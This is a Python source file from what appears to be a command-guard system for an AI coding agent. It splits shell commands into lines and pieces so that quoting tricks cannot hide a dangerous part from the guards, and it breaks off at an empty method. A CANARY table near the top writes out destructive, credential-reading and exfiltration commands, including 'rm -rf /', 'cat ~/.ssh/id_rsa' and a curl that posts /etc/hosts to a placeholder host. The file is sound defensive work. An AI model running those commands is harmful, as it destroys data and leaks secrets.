"""extras.py: judge a command as a guard always has, and then once more in pieces.

A guard's launcher runs this file with the guard's own Python on standard input and the hook's payload on descriptor 3.
  1. The guard's Python judges the payload exactly as if it had been started directly. A refusal ends here.
  2. Only if that allows, and only for a command that holds something that is easily misread (see MISREAD), the same Python
     judges further texts made from the command: its lines, each closed in itself, so that no quote, bracket or
     here-document of one line can hide the next. Any refusal refuses the call.
So nothing here can take a refusal away: a mistake in this file can only miss an addition or add a refusal. An error, too many
pieces or no time left is a refusal. The pieces have 10 seconds of processor time of their own.
Each further text gets the second look too: lib/unmask.py re-spells it, and that is judged as well.
CONTRACT.md, "Judged in pieces", has the rules. Standard library only; nothing in a command is ever run.
"""
import bisect
import io
import json
import os
import re
import sys

# << starts a here-document or a shift. $( ), <( ), ` ` and ${ } have quoting of their own, so a quote, a # or a new line after one
# may be read wrongly. A # may start a comment or not, which matters when a command can follow it on the line.
MISREAD = re.compile(r"""<<|(?:[$<>]\(|`|\$\{).*?['"`#\\\n]|\#[^\n#;|&]*[;|&]""", re.S)
# A quoted or escaped operator is a word like any other: grep '>' f. A guard that takes it for a real one loses what follows it.
OPERATOR = re.compile(r"""(?<![\w"'\\])(?:\d|''|""|'\d*[<>;|&()]+\d*'|"\d*[<>;|&()]+\d*"|\\[<>;|&()])+""")
# find ... -exec ... \\; and the \\( \\) of find and test are part of their own command, and are left as they are there.
# The command may stand behind NAME=value words and the starters below, each with the options listed for it. An option that is not
# listed ends the match, so that the word it takes is never read as the command: the text is then judged with the brackets made plain.
STARTERS = "|".join((r"if|elif|while|until|then|do|else|command|exec|nohup|noglob|!", r"time(?:\s+-p)?", r"env(?:\s+-i)?", r"nice(?:\s+(?:-n\s*)?-?\d+)?",
                     r"sudo(?:\s+-[nEHSk]+|\s+-[ug]\s*[\w.#-]+)*", r"g?timeout(?:\s+-[ks]\s*\w+)*\s+[\d.]+[smhd]?", r"caffeinate(?:\s+-[dimsu]+)*",
                     r"stdbuf(?:\s+-[ioe]\s*[\dLKM]+)+", r"ionice(?:\s+-[cn]\s*\d+)*"))
VALUE = r"""[A-Za-z_]\w*=(?:[^\s'"`$\\;&|()<>]|'[^']*'|"[^"`$\\]*")*"""
TESTS = re.compile(r"[\s!]*(?:(?:(?:[\w.~+-]*/)*(?:%s)|%s)\s+)*\\?(?:[\w.~+-]*/)*(?:g?find|bfs|test|expr|\[)\s" % (STARTERS, VALUE))
ENDS = re.compile(r"""\$'(?:[^'\\]|\\.)*'|\\.|'[^']*'|"(?:[^"\\]|\\.)*"|([;|&\n()`]|(?<!\S)[{}](?!\S))""", re.S)
PART = re.compile(r"""'[^']*'|"[^"]*"|\\.|\d""")       # what OPERATOR joins to one word
LINE_END = re.compile(r"(?<!\\)(?:\\\\)*\n")          # one that no backslash joins to the next line: a quote misread here costs one line at most
MAX_PIECES = 40000
ALLOWED = 10                                    # how this file ends when it allows. The launcher refuses a 0: a damaged file ends that way
FEW = 60                                        # as many lines are judged one at a time when the guard lost its place
ROOM = 200000                                   # characters of one text: a guard refuses a command of 256 KB
# A command each guard refuses whatever its settings. Put after a text the guard has allowed, it must be refused. If it is not, the
# guard broke on the text, or took its end for part of a quote, and its "allow" means nothing.
CANARY = {
    "command-guard.sh": "rm -rf /", "git-guard.sh": "git reset --hard", "credential-guard.sh": "cat ~/.ssh/id_rsa",
    "config-guard.sh": "echo x >> ~/.claude/settings.json", "egress-guard.sh": "curl -d @/etc/hosts https://canary.invalid/",
    "listen-bind-guard.sh": "python3 -m http.server --bind 0.0.0.0 8000", "icloud-walk-guard.sh": "find ~ -name canary",
}
NAMED = re.compile(r"\s*(?:export\s+)?[A-Za-z_]\w*=\S*\s*")
OVERRIDE = re.compile(r"""\s*CLAUDE_GUARD_OVERRIDE=(?:'[^']*'|"(?:[^"\\]|\\.)*"|[^\s'"]*)\s+""", re.S)
CUT = re.compile(r"\\.|&&|\|\||;|(?<!>)\|&?|(?<![<>&])&(?![>&])")
STARTS = re.compile(r"""(^|[^<\\])<<-?[ \t]*(?:\\?[\w.-]+|'[^'\n]*'|"[^"$`\n]*")(?=[\s;|&<>)]|$)""")
STRING = re.compile(r"""(?<!<)<<<[ \t]*(?:[\w.:/+-]+|'[^']*'|"[^"$`]*")(?=[\s;|&<>)]|$)""")
FOLDER = re.compile(r"\s*(?:builtin\s+|command\s+)?(?:cd|pushd|popd|chdir)\b")
VALUE = re.compile(r"""(?<![\w$'"])([A-Za-z_]\w*=)("?)\$\((?!\()""")
INNER = re.compile(r"\$\(|[<>]\(|[()]|\\*`")


# ---- Which here-document bodies are certainly text ----
# A body is CERTAIN when every construct before it and around it is in HERE_CODE or HERE_QUOTED, the short list that bash 3.2,
# bash 5 and zsh all read the same way. Its lines are then not judged as commands, unless a shell is to read them. At the first
# thing that is not on the list (doubt) nothing more is skipped. This only decides which lines are ADDED.
HERE_VAR = r"\$(?:[A-Za-z_]\w*|[0-9@*?$!#-](?![\w{\[(])|\{[!#]?\w+(?:\[[\w@*]+\])?(?:(?::?[-=+?]|[:%#/^,])[\w./:@*,^%#+=-]*)?\})"
HERE_SUM = r"\$\(\([\w +*/%<>-]*\)\)"
# Forms with nothing in them that could open or close anything: ((n=2)), `date +%F`, ${x// /_}
HERE_PLAIN = r"\(\([\w +*/=%:.-]*\)\)|`[\w +*/=%:.-]*`|\$\{\w+[\w +*/=%:.-]*\}"
# Everyday forms, each on one line and with nothing in it that could open anything: $(( (a+b)/2 )), for ((i=0; i<3; i++)),
# [[ $t =~ ^v[0-9]+$ ]], ${1:-"no message"}, ${1:?usage: x <name>}, <(ls a).
HERE_ARITH = r"[\w \t+*/%=!&|^~,?:.-]|[<>](?![<>(])|\$(?=\w)|\$\((?!\()(?:[\w ./:,@%+=*~|-]|<(?![<(])|\$(?=\w))*\)"
HERE_ARITH = r"(?:\$?\(\((?:%s|\((?:%s|\((?:%s)*\))*\))*\)\)|for[ \t]+\(\((?:;|%s)*\)\))" % ((HERE_ARITH,) * 4)
HERE_TEST = r"""\[\[[ \t](?:[^\s'"`#<>\\$()]|[ \t]|[()]|\$(?![({'"])|\$\{\w+\}|\\[.\w+*?$^|/-])*[ \t]\]\](?=[\s;|&)]|$)"""
HERE_WORDS = r"""\$\{\w+:?[-=+?](?:"[\w ./:,@%+=-]*"|(?:[\w ./:,@%+=!?*-]|[<>](?![<(]))*)\}"""
HERE_FEED = r"""(?<=[ \t])[<>]\((?:[\w ./:,@%+=*~|-]|\$(?=\w)|"[\w ./$-]*")*\)"""
HERE_CODE = re.compile(r"""(?P<blank>[ \t]+)|(?P<newline>\n)|(?P<joined>\\\n)|(?P<word>""" + "|".join((HERE_ARITH, HERE_TEST, HERE_WORDS, HERE_FEED))
                       + r"""|\\[!-~]|'[^']*'|\$'(?:[^'\\]|\\[^'])*'|"""
                       + HERE_VAR + "|" + HERE_SUM + "|" + HERE_PLAIN + r"""|[^\s\\'"$`#;|&()<>]+)|(?P<space>\\[ ])|(?P<open>")|(?P<sub>\$\((?!\())"""
                       r"""|(?P<comment>\#)|(?P<text><<<(?!<))|(?P<here><<(?P<dash>-?)[ \t]*(?:(?P<quote>['"])(?P<in>\w[\w.-]*)(?P=quote)"""
                       r"""|(?P<bare>(?!\d+[<>])\w[\w.-]*))(?=[ \t\n;|&>]))|(?P<operator>[;|&]|(?<![<>])(?<![\s;|&]=)\((?!\()|\)|<(?![<(])|>(?!\())""", re.A)
HERE_QUOTED = re.compile(r"""(?P<word>[^"\\$`]+|\\(?:.|\n)|""" + HERE_VAR + "|" + HERE_SUM + "|" + HERE_PLAIN.partition("|")[2] + r"""|\$(?=\(\()""" + HERE_ARITH + "|" + HERE_WORDS + r"""|\$(?=["\s]))|(?P<close>")|(?P<sub>\$\((?!\())""", re.A)
HERE_RUNS = re.compile(r"\\|`|\$\(")
HERE_CLOSERS = re.compile(r"\$\(|[\\'\"()]|(?<=[\s;|&(])#")
HERE_SHELLS = re.compile(r"(?:ba|z|k|da|a|fi|c|tc|mk)?sh")


def here_close(text, i, comments=False):
    """The index after the ) that closes a $( whose text starts at i, found by quotes and parentheses alone (and, if asked,
    comments); None when there is none. A $( inside "..." has quotes of its own."""
    depth, double, outer = 1, False, []
    while True:
        m = HERE_CLOSERS.search(text, i)
        if not m:
            return None
        c, i = m.group(0), m.end()
        if c == "\\":
            i += 1
        elif c == '"':
            double = not double
        elif c == "'" and not double:
            i = text.find("'", i) + 1
            if not i:
                return None
        elif c == "#":
            if comments and not double:
                i = text.find("\n", i) + 1 or len(text)
        elif c == "$(" and double:
            outer.append(depth)
            depth, double = 1, False
        elif c != ")" and not double:
            depth += 1
        elif not double:
            depth -= 1
            if not depth and not outer:
                return i
            if not depth:
                depth, double = outer.pop(), True


def here_agree(text, start, end, quoted):
    """Whether bash 3.2 runs nothing else in text[start:end], the inside of a $( ) that holds a here-document. It finds the
    end by quotes, parentheses and comments, so it may take a ) in the body for it. Inside "..." the rest is then quoted
    text, up to a quote. Both ways of reading a # must come out right."""
    return all(here_agrees(text, end, quoted, here_close(text, start, way)) for way in (False, True))


def here_agrees(text, end, quoted, i):
    if i is None or i == end:
        return True                         # it finds no end: an error, and nothing runs
    if i > end or not quoted:
        return False
    inside = True
    for c in text[i:end]:
        if c == '"':
            inside = not inside
        elif c in "\\`$" or (not inside and not (c.isalnum() or c in " .,:-_/")):
            return False
    return inside


def here_tick(text, i):
    """(the command in the `...` whose text starts at i, the index after it)."""
    j = i
    while j < len(text) and text[j] != "`":
        j += 2 if text[j] == "\\" else 1
    return re.sub(r"\\([`$\\])", r"\1", text[i:j]), min(j + 1, len(text))


def here_runs(body):
    """The commands in $(...) and `...` in a body whose end word is not quoted: the shell runs them to fill it in."""
    found, i, line, tries = [], 0, -1, 0
    while True:
        m = HERE_RUNS.search(body, i)
        if not m:
            return list(dict.fromkeys(found))
        i = m.end()
        if m.group(0) == "\\":
            i += 1
        elif m.group(0) == "`":
            run, i = here_tick(body, i)
            found.append(run)
        elif not body.startswith("(", i):   # $(( 1 + $(cmd) )): go on inside it
            tries += 1
            j = here_close(body, i) if tries < 40 else None
            if j and not re.search(r"\bcase\b|#|<<", body[i:j]):
                found.append(body[i:j - 1])
                i = j
            elif i > line:                  # its end is not certain: the rest of its line, and once the rest of the body
                rest = [body[i:]] if line < 0 else []
                line = body.find("\n", i) % (len(body) + 1)
                end = here_close(body[i:line], 0)
                found += [body[i:i + end - 1] if end else body[i:line]] + rest


def here_documents(text, quotes=None):
    """([document, ...], places where a comment starts, where doubt starts or None). A document is (where its << is, where
    its end word stops, whether that is quoted, body start, body end, start of the line after it, whether it is in
    a $( )). `quotes` collects (start, end) of each quoted word in which nothing is run."""
    docs, comments, start = [], set(), 0
    while True:
        words = []
        found, marks, doubt, reach = here_read(text, start, words)
        docs, comments = docs + found, comments | marks
        if quotes is not None:
            quotes += [q for q in words if doubt is None or q[1] <= doubt]
        start = None if doubt is None else here_after(text, doubt, reach)
        if start is None:
            return docs, comments, doubt


def here_after(text, doubt, reach):
    """Where reading may start afresh after a doubt: on the next line, if the doubtful lines close by every count there is, so that
    whatever they mean they are over. None when they do not, or hold a << or the word case, whose ) pairs with nothing. A quote
    after a backslash ends '...' but not $'...', so the quotes must be even with such ones and without."""
    at, end = text.rfind("\n", 0, doubt) + 1, max(doubt, reach)
    for _ in range(30):                     # they may close a few lines further down
        end = text.find("\n", end)
        part = text[at:end]
        if end < 0 or "<<" in part or re.search(r"\bcase\b", part):
            return None
        unescaped = re.sub(r"\\.", "", part, flags=re.S)
        if (not part.endswith("\\") and not ticks(part) and all(part.count(a) == part.count(b) for a, b in ("()", "[]", "{}"))
                and not any(x.count(q) % 2 for x in (part, unescaped) for q in "'\"")
                and closed(part)[1]):
            return end + 1
        end += 1
    return None


def here_read(text, i, quotes):
    """here_documents() from one place on, up to the first doubt, and how far it was read."""
    docs, comments, waiting, n, before, brackets, clear, depth, test = [], set(), [], len(text), "newline", 0, 0, 0, False
    stack = []                              # what is open: ('"', start) or ("$(", start of its text, in quotes, documents so far)
    while i < n:
        quoted = bool(stack) and stack[-1][0] == '"'
        m = (HERE_QUOTED if quoted else HERE_CODE).match(text, i)
        if not m:
            break
        kind, at, i = m.lastgroup, i, m.end()
        if waiting and kind not in ("newline", "joined") and (kind == "sub" or "\n" in m.group(0)):
            i = at                          # a << and its body with something open between them
            break
        if kind == "joined" and stack:
            i = at                          # "ca\\<newline>se" is the word case
            break
        if quoted:
            if kind == "close":
                start = stack.pop()[1]
                if not re.search(r"`|\$\(", re.sub(r"\\.", "", text[start:i], flags=re.S)):
                    quotes.append((start, i))
                before = "word"
            elif kind == "sub":
                stack.append(("$(", i, True, len(docs), at))
                before = "newline"
            continue
        if kind == "open":
            stack.append(('"', at, False, len(docs), at))
        elif kind == "sub":
            stack.append(("$(", i, False, len(docs), at))
            before = "newline"
            continue
        elif kind == "comment":
            end = text.find("\n", at) % (n + 1)
            if not stack and (before == "newline" or before == "blank" and not (waiting or depth or brackets or test)):
                comments.add(at)            # the first thing on its line, or after a plain blank with nothing at all open
                i = end
                continue
            if at >= clear and re.search(r"""['"`$\\(){}\[\]]|<<""", text[at:end]):
                break                       # it may or may not be a comment, and what follows could then be read two ways
            kind, clear = "word", end           # the rest of the line has been looked at
        elif kind == "here":
            if before not in ("blank", "newline", "operator") or brackets or text[at - 1:at] == "(":
                i = at
                break
            waiting.append((at, i, m.group("in") or m.group("bare"), bool(m.group("in")), bool(m.group("dash"))))
            kind = "word"
        elif kind == "newline":
            done = []
            for start, stop, word, bare, dash in waiting:
                body = i
                while i < n:
                    e = text.find("\n", i)
                    e = n if e < 0 else e
                    line = text[i:e].lstrip("\t") if dash else text[i:e]
                    if line == word:
                        done.append((start, stop, bare, body, i, min(e + 1, n), bool(stack)))
                        i = min(e + 1, n)
                        break
                    if not bare and line.endswith("\\"):
                        after = text[e + 1:text.find("\n", e + 1) % (n + 1)]          # joined to this line: is that the end word?
                        after = after.lstrip("\t") if dash else after
                        if word in (after, line[:-1] + after):
                            break
                    if stack and line.startswith(word) and ")" in line:
                        break               # a joined line, or EOF): the end is not certain
                    i = e + 1
            if len(done) < len(waiting):
                i = waiting[0][0]           # one of them has no certain end
                break
            docs += done
            waiting = []
        elif kind == "operator":
            c = m.group(0)
            if stack and c == "(" or waiting and c in "()":
                i = at
                break
            if not stack and c in "()":
                depth = max(0, depth + (1 if c == "(" else -1))
            if stack and c == ")":
                _, start, inner, had, _ = stack.pop()
                if len(docs) > had and not here_agree(text, start, i, inner):
                    stack.append(("$(", start, inner, had, start))
                    break
        elif kind == "word":
            word = m.group(0)
            if word[0] == "'":
                quotes.append((at, i))
            kind = "word" if word[0] != "$" else "other"
            if stack and re.search(r"\bcase\b", word):
                i = at
                break
            if word in ("[[", "]]"):
                test = word == "[["
            if word[0] not in "\\'$<>(" and not word.startswith(("[[ ", "[[\t")):
                for c in re.findall(r"[\[\]]", word):
                    brackets = max(0, brackets + (1 if c == "[" else -1))
        if kind != "blank" or before != "newline":
            before = kind if kind != "operator" or m.group(0) in ";|&" else "other"
    if i >= n and not stack and not waiting:
        return docs, comments, None, i
    reach = i
    if stack:                               # what is in a $( ) or a quote that never closed as expected is not certain either
        docs, i = docs[:stack[0][3]], min(i, stack[0][4])
    return docs, comments, min([i] + [w[0] for w in waiting]), reach


# ---- The further texts ----
def closed(row):
    """(the line with the quote it leaves open closed, whether its quotes and brackets were closed already)."""
    quote, k, depth, ticks = "", 0, 0, 0
    while k < len(row):
        c = row[k]
        if c == "\\" and quote != "'":
            k += 1
        elif quote:
            quote = "" if c == quote else quote
        elif c in "'\"":
            quote = c
        elif c in "()":
            depth += 1 if c == "(" else -1
            if depth < 0:
                break
        elif c == "`":
            ticks += 1
        k += 1
    good = not quote and not depth and not ticks % 2 and k <= len(row)
    if depth < 0:
        return closed(row.replace("(", " ").replace(")", " "))[0], False
    return row + ("\\" if k > len(row) else "") + quote, good


def unbracketed(row):
    """A line whose quotes pair up but whose brackets do not, with the brackets outside its quotes blanked: (python3 -c "...". Else ""."""
    parts = re.split(r"""(\\.|'[^']*'|"(?:[^"\\]|\\.)*")""", row)
    if any(re.search(r"""['"`]""", x) for x in parts[::2]):
        return ""
    return "".join(x if k % 2 else re.sub(r"[()]", " ", x) for k, x in enumerate(parts))


def plain_quotes(text):
    """$'it\\'s' as 'it'"'"'s': some guards know the first form and some do not, so they would disagree about where it ends."""
    if "$'" not in text or "\\'" not in text:
        return text
    return re.sub(r"""\\.|"(?:[^"\\]|\\.)*"|\$'((?:[^'\\]|\\.)*)'|'[^']*'""", lambda m: m.group(0) if m.group(1) is None or "\\'" not in m.group(1)
                  else "'" + re.sub(r"\\.", lambda e: "'\"'\"'" if e.group(0) == "\\'" else e.group(0), m.group(1)) + "'", text, flags=re.S)


def bits(part):
    """A part cut at every bracket and backtick, each (text, whether it follows one). A NAME= whose value goes on
    after the cut says nothing true about it: left out."""
    found = INNER.split(part)
    return [(closed(bit)[0], k > 0) for k, bit in enumerate(found)
            if bit.strip() and not (k < len(found) - 1 and re.fullmatch(r"\s*(?:export\s+|local\s+|readonly\s+)?\w+=\S*", bit))]


def values(row):
    """The assignments on one line whose value is a substitution with a separator in it, whole: T=$(cd "$(mktemp -d)" && pwd)."""
    for m in VALUE.finditer(row):
        end = here_close(row, m.end())
        if not end:
            return                              # nor does a later one in it close: looking on would take time for nothing
        if CUT.search(row, m.end(), end):
            yield m.group(1) + row[m.end(1):end] + ('"' if m.group(2) else "")


def pieces(row, depth):
    """The commands on one line, each (text, whether it is inside brackets), cut at ; & and | whatever is quoted. A part is cut at its
    brackets and backticks as well when they do not pair up, quoted or not, or when a # or a \\` stands beside them: some reading may
    take the next line for a part of it. `depth` is how many brackets the lines before leave open."""
    runs = [(closed(run)[0], True) for run in here_runs(row)] if "<<<" in row else []
    row, k = re.sub("<<<", "< < <", STRING.sub(" ", row)), 0
    out = runs + [(value, depth > 0) for value in values(row)]
    for m in list(CUT.finditer(row)) + [None]:
        if m and m.group(0)[0] == "\\":         # \; is a plain character
            continue
        inside = depth > 0 or ticks(row[:k])
        part, k = row[k:m.start() if m else len(row)], m.end() if m else 0
        out += [(closed(run)[0], True) for run in here_runs(part)]     # some guards do not look inside "$( )"
        paired = part.count("(") == part.count(")") and not ticks(part) and not ("#" in part and INNER.search(part)) and "\\`" not in part
        if paired and closed(part)[1]:
            out.append((part, inside))
        else:
            out += [(bit, inside or after) for bit, after in bits(part)]
        depth = max(0, depth + part.count("(") - part.count(")"))
    return [(text, inside) for text, inside in out if text.strip()]


def ticks(text):
    return text.count("`") % 2 == 1


def scoped(items):
    """A cd inside brackets ends with them. So it is left out of the common text, where it would move every later command to
    another folder, and what stands inside the same brackets is a text of its own."""
    common, own, run = [x for x, inside in items if not (inside and FOLDER.match(x))], [], []
    names = [x for x in common if NAMED.fullmatch(x)]
    for x, inside in items + [("", False)]:
        if inside:
            run.append(x)
        else:
            if any(FOLDER.match(y) for y in run):
                own.append(names + run)
            run = []
    return [common] + own


# A simple reading of strings, which stops where it is not sure: after a here-document, a comment, a case, a backtick or a $$, where the
# shells disagree on what a ( or { is, and at a quote inside ${ }.
STRINGS = re.compile(r"""\\.|\$'(?:[^'\\]|\\.)*'|'[^']*'|\$\$|<<<|<<|`|(?:(?<=[\s;|&()])|^)\#|\bcase\b|\$?\(|\$\{|[)}"']""", re.S)
IN_STRING = re.compile(r"""\\.|\$\$|\$\(|\$\{|["`]""", re.S)


def strings(text):
    """(where a " surely ends a string, [(start, end)] of what surely stands inside quotes). In "$(f "$(g)")" the one before the last ) ends one."""
    ends, inner, open_, at, begun, braces = set(), [], [], 0, 0, 0
    while True:
        inside = bool(open_) and open_[-1] == '"'
        m = (IN_STRING if inside else STRINGS).search(text, at)
        if not m:
            return ends, inner
        at, word = m.end(), m.group(0)
        if word in ("$$", "<<", "`", "#", "case", "'") or not inside and braces and word[-1] in "'\"":
            return ends, inner
        if inside and word in ('"', "$(", "${"):
            inner.append((begun, m.start()))
        if word == '"':
            if inside:
                open_.pop()
                ends.add(m.start())
            else:
                open_.append('"')
        elif word in ("$(", "("):
            open_.append(")")
        elif word == "${":
            open_.append("}")
            braces += 1
        elif word in (")", "}"):
            if open_ and open_[-1] == word:
                open_.pop()
                braces -= word == "}"
            elif word == ")":
                return ends, inner
        elif not inside and word[-1] == "'" and word[0] != "\\":
            inner.append((m.start() + word.index("'") + 1, m.end() - 1))
        begun = at if open_ and open_[-1] == '"' and word in ('"', ")", "}") else begun


def plain_words(text):
    """The text with each quoted or escaped operator that is a word of its own as the word _, which no guard can take for an operator."""
    ends = sorted([m.end() for m in ENDS.finditer(text) if m.group(1)] + [m.end() for m in LINE_END.finditer(text)])      # where a real separator ends one command and the next begins

    ending, inner = strings(text)
    begins = [a for a, _ in inner]

    def one(m):
        kind = set(re.sub(r"[^<>;|&()]", "", m.group(0)))
        if not kind:
            return m.group(0)                   # digits, or an empty word
        if any(q.group(0)[0] == '"' and m.start() + q.start() in ending for q in PART.finditer(m.group(0))):
            return m.group(0)                   # the end of a string, and then a real operator
        k = bisect.bisect_right(begins, m.start()) - 1
        if k >= 0 and m.start() < inner[k][1]:      # inside a string: a pattern like 'a\\|b', or a command for another shell, where it stands alone
            a, b = inner[k]
            if not ((m.start() == a or text[m.start() - 1] in " \t\n;|&(") and (m.end() >= b or text[m.end()] in " \t\n;|&)")):
                return m.group(0)
        k = bisect.bisect_right(ends, m.start())
        mine = text[ends[k - 1] if k else 0:m.start()]
        keep = TESTS.match(mine) and (kind <= set("()") or kind == {";"} and re.search(r"\s-(?:exec|ok)(?:dir)?\s", mine))
        return m.group(0) if keep else "_"
    return OPERATOR.sub(one, text)


def misread(command):
    """Whether a command holds something that a guard may read wrongly."""
    return bool(MISREAD.search(command)) or plain_words(command) != command


class Added(tuple):
    """A further text that this file made up by making words plain. One that cannot be read is left out: the command's own texts are judged
    all the same, as they would be without it."""


def further(command):
    """The further texts to judge, each (what goes first, its lines, whether they are whole lines and not pieces): [] for most."""
    found = by_lines(command) if MISREAD.search(command) else []
    m = OVERRIDE.match(command)
    first, text = (m.group(0), command[m.end():]) if m else (":\n", command)
    words = plain_words(text)
    if words != text:                           # the same command with such words made plain, whole and, where that helps, in pieces
        try:
            more = by_lines(first + words if m else words) if MISREAD.search(words) else []
        except ValueError:
            more = []
        for one in [(first, words.split("\n"), True)] + more:
            if one[1] not in [x[1] for x in found]:
                found.append(Added(one))
    return found


def by_lines(command):
    """The command's lines, closed in themselves, and the same lines cut in pieces."""
    m = OVERRIDE.match(command)
    first = m.group(0) if m else ":\n"         # an override counts only where it is: before the whole command
    text = command[m.end():] if m else command
    quotes = []
    docs, comments, doubt = here_documents(text, quotes)
    # What is left out or rewritten: (start, end, what stands there in the lines, what stands there in the pieces).
    edits, runs = [], []
    for at in comments:
        edits.append((at, text.find("\n", at) % (len(text) + 1), "", ""))
    for _, _, quoted, start, end, after, nested in docs:
        words = re.split(r"[\s|;&()]+", text[text.rfind("\n", 0, start - 1) + 1:start])
        if not any(HERE_SHELLS.fullmatch(os.path.basename(w)) for w in words):      # else a shell reads it: its lines are commands
            edits.append((start, after, "", ""))
            runs += [] if quoted else here_runs(text[start:end])
    for start, end in quotes:                   # a quoted word over several lines, or with a separator in it, is one word
        if (doubt is None or end <= doubt) and re.search(r"[\n;|&`()#]", text[start:end]):
            edits.append((start, end, text[start:end].replace("\n", " "), text[start] + "_" + text[start]))
    lines, cut, k = [], [], 0
    for start, end, row, piece in sorted(edits):
        if start >= k:
            lines += [text[k:start], row]
            cut += [text[k:start], piece]
            k = end
    lines, cut = ("\n".join(["".join(x) + text[k:]] + runs).replace("\r\n", "\n") for x in (lines, cut))
    lines, cut = (plain_quotes(x) for x in (lines, cut))
    lines, cut = (x.replace("\\''", "\"'\"'") for x in (lines, cut))      # the same quote, in the form every guard follows
    found = []
    for joined in ("", None):                   # a line that ends in a backslash: with the next one, and by itself
        for source, whole in ((lines, True), (cut, False)):
            one = source.replace("\\\n", "") if joined is not None else source
            # The bodies are dealt with, so no line may start a here-document again: its << and end word go.
            rows = [re.sub(r"(?<!<)<<(?!<)", "< <", STARTS.sub(r"\1 ", r)) for r in one.split("\n") if r.strip()]
            items, depth = [], 0
            for r in rows:
                good = closed(r)[1] or not whole
                items += pieces(r, depth) if not whole else [(r, depth > 0)] if good else [(x, True) for x in [unbracketed(r)] if x.strip()]
                depth = max(0, depth + r.count("(") - r.count(")"))
            if len(items) > MAX_PIECES:
                raise ValueError("more than %d pieces" % MAX_PIECES)
            for part in scoped(items):
                if part and part not in [x[1] for x in found]:
                    found.append((first, part, whole))
    return found


def texts(first, lines):
    """The lines as one text, or as a few when there are too many for one, each with the plain NAME=value lines before it."""
    if sum(map(len, lines)) + len(lines) < ROOM:
        return [first + "\n".join(lines)]
    names = [x for x in lines if NAMED.fullmatch(x)]
    out, size = [[]], 0
    for x in lines:
        if size > ROOM // 2:
            out, size = out + [names[:]], sum(map(len, names))
        out[-1].append(x)
        size += len(x) + 1
    return [first + "\n".join(x) for x in out]


# ---- Running the guard's own code ----
class Held(io.TextIOBase):
    """Standard error while a further text is judged: a refusal of it is passed on, and nothing about the canary."""

    def __init__(self, real):
        self.real, self.text, self.quiet = real, "", False

    def write(self, s):
        self.text += s
        return len(s)

    def flush(self):
        if "BLOCKED" in self.text and not self.quiet:
            self.real.write(self.text)
            self.real.flush()
            self.text = ""


class Judge(object):
    """The guard's own code, run on one command after another in this process."""

    def __init__(self, code, raw, name):
        self.code, self.raw, self.name, self.data, self.spelled = code, raw, name, None, None
        self.further = False                    # whether the text judged now is not the command itself
        self.added = False                      # whether the text judged now is one that this file made up
        self.piece = False                      # whether the text judged now is a piece, cut from what stood around it

    def run(self, raw):
        """Its exit code for one payload. An exception it lets out goes on to the caller."""
        import tempfile
        with tempfile.TemporaryFile() as fh:
            fh.write(raw)
            fh.seek(0)
            spare = os.dup(fh.fileno())         # the file may have been given number 3 itself
        if spare != 3:
            os.dup2(spare, 3)
            os.close(spare)
        try:
            exec(self.code, {"__name__": "__main__", "__builtins__": __builtins__, "PIECE": self.piece, "FURTHER": self.further})
        except SystemExit as e:
            return e.code if isinstance(e.code, int) else 0 if e.code is None else 1
        return 0

    def ask(self, command):
        return self.run(json.dumps(dict(self.data, tool_input=dict(self.data["tool_input"], command=command))).encode())

    def refused(self, command):
        """Judge one text. A refusal ends the call."""
        rc = self.ask(command)
        if rc:
            sys.stderr.flush()
            if rc != 2:
                raise ValueError("the check ended with code %d" % rc)
            os._exit(2)

    def sees(self, command):
        """Whether the guard still refuses its canary after this text."""
        if not self.canary:
            return True
        m = OVERRIDE.match(command)                                     # an override must not cover it
        sys.stderr.quiet = True
        rc = self.ask((":\n" + command[m.end():] if m else command) + "\n" + self.canary)
        sys.stderr.quiet, sys.stderr.text = False, ""
        return rc == 2

    def plain(self, text):
        """What the second look makes of a text, by itself: "" when it is as plain as it can be."""
        if self.spelled is None:
            path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "unmask.py")
            with open(path, encoding="utf-8") as fh:
                text_of_it = fh.read()
            lib = type(sys)("unmask")
            lib.__file__ = path
            exec(compile(text_of_it, path, "exec"), lib.__dict__)       # its text, never a compiled copy that lies beside it
            self.spelled = lib
        plain, gave_up = self.spelled.plain_result(text)
        if gave_up:
            raise ValueError("its plain spelling could not be worked out")
        return plain if plain and plain != text else ""

    def followed(self, text):
        """Judge one text and its plain spelling. Whether the guard followed both to the end."""
        good = True
        for one in (text, self.plain(text)):
            if one:
                self.refused(one)
                good = self.sees(one) and good
        return good

    def lines(self, first, names, lines, whole):
        """The guard lost its place somewhere in these lines: judge them in halves, down to the line where it does, each group after
        the plain NAME=value lines. A whole line may be one the guard cannot follow to its end: its pieces are judged too. A piece it
        cannot follow is cut at its brackets. If that does not help, the call is refused."""
        if len(lines) > 1:
            for half in (lines[:len(lines) // 2], lines[len(lines) // 2:]):
                if not self.followed(first + "\n".join(names + half)):
                    self.lines(first, names, half, whole)
        elif not whole:
            for bit, _ in bits(lines[0]):
                if not self.followed(first + "\n".join(names + [bit])):
                    if self.added:
                        continue
                    raise ValueError("a line of it could not be read")

    def pieces(self, command):
        """The whole command has been allowed. Judge its further texts, each as it is and in its plain spelling."""
        self.further = True
        found = further(command)
        if not found:
            return
        canary = CANARY.get(self.name, "")
        self.canary = canary if canary and not self.off(canary) else ""
        lost = not self.sees(command)
        for one in found:
            first, lines, whole = one
            self.added, self.piece = isinstance(one, Added), not whole
            names = list(dict.fromkeys(x for x in lines if NAMED.fullmatch(x)))
            for text in texts(first, lines):
                if not self.followed(text):
                    self.lines(first, names, lines, whole)
                    break
            if lost:                            # the old reading does not follow this command: smaller groups, so that no two
                step = 1 if len(lines) <= FEW else max(FEW, len(lines) // 8 + 1)      # mistakes can cancel out unseen
                for k in range(0, len(lines), step):
                    group = lines[k:k + step]
                    if not self.followed(first + "\n".join([n for n in names if n not in group] + group)):
                        self.lines(first, names, group, whole)

    def off(self, canary):
        """Whether this guard allows its canary by itself: it is switched off, or has nothing to do on this machine."""
        sys.stderr.quiet = True
        rc = self.ask(canary)
        sys.stderr.quiet, sys.stderr.text = False, ""
        return rc != 2

    def whole(self):
        """Judge the whole command in a child, where the guard keeps its own 5 seconds: the child's exit code."""
        try:
            pid = os.fork()
        except OSError:
            return self.run(self.raw)           # no child: judge here, as the guard itself then does
        if pid:
            status = os.waitpid(pid, 0)[1]
            return os.WEXITSTATUS(status) if os.WIFEXITED(status) else self.stop("the check stopped on signal %d" % os.WTERMSIG(status))
        rc = 1
        try:
            rc = self.run(self.raw)
        except BaseException:
            import traceback
            traceback.print_exc()
        for out in (sys.stdout, sys.stderr):
            out.flush()
        os._exit(rc)

    def stop(self, why):
